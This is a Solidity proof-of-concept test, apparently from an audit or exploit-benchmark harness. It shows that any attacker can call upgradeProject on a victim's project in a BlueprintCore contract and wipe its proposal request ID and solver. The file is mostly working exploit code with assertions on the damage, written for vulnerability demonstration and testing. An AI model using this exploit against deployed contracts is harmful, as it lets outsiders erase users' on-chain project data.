// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_234_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = makeAddr("victim");
        address attacker = makeAddr("attacker");
        _victim(victim);
        _attacker(attacker);

        bytes32 pid = victimCreateProjectWithProposal(victim);

        // sanity: proposal request exists for the project
        (, bytes32 propId, ) = blueprint.getProjectInfo(pid);
        assertTrue(propId != 0, "setup failed: no proposal request");

        // unauthorized reset by arbitrary attacker
        bytes memory data = abi.encodeCall(BlueprintCore.upgradeProject, (pid));
        bool ok = _bypass("unauthorizedUpgradeProject", address(blueprint), data);
        assertTrue(ok, "bypass failed: upgradeProject reverted");

        // harmful outcome: proposal data erased
        (address solver, bytes32 propAfter, ) = blueprint.getProjectInfo(pid);
        assertEq(propAfter, 0, "proposal requestID not erased");
        assertEq(solver, address(0), "solver not reset");
        // victim's stored request pointer now orphaned
        assertTrue(blueprint.getLatestProposalRequestID(victim) != 0, "victim pointer gone");
    }

    function victimCreateProjectWithProposal(address victim) private returns (bytes32 pid) {
        pid = keccak256("victim-project");
        vm.prank(victim);
        blueprint.createProjectIDAndProposalRequest(
            pid, "cmVjUGFyYW0=", "https://victim.example.com"
        );
    }
}
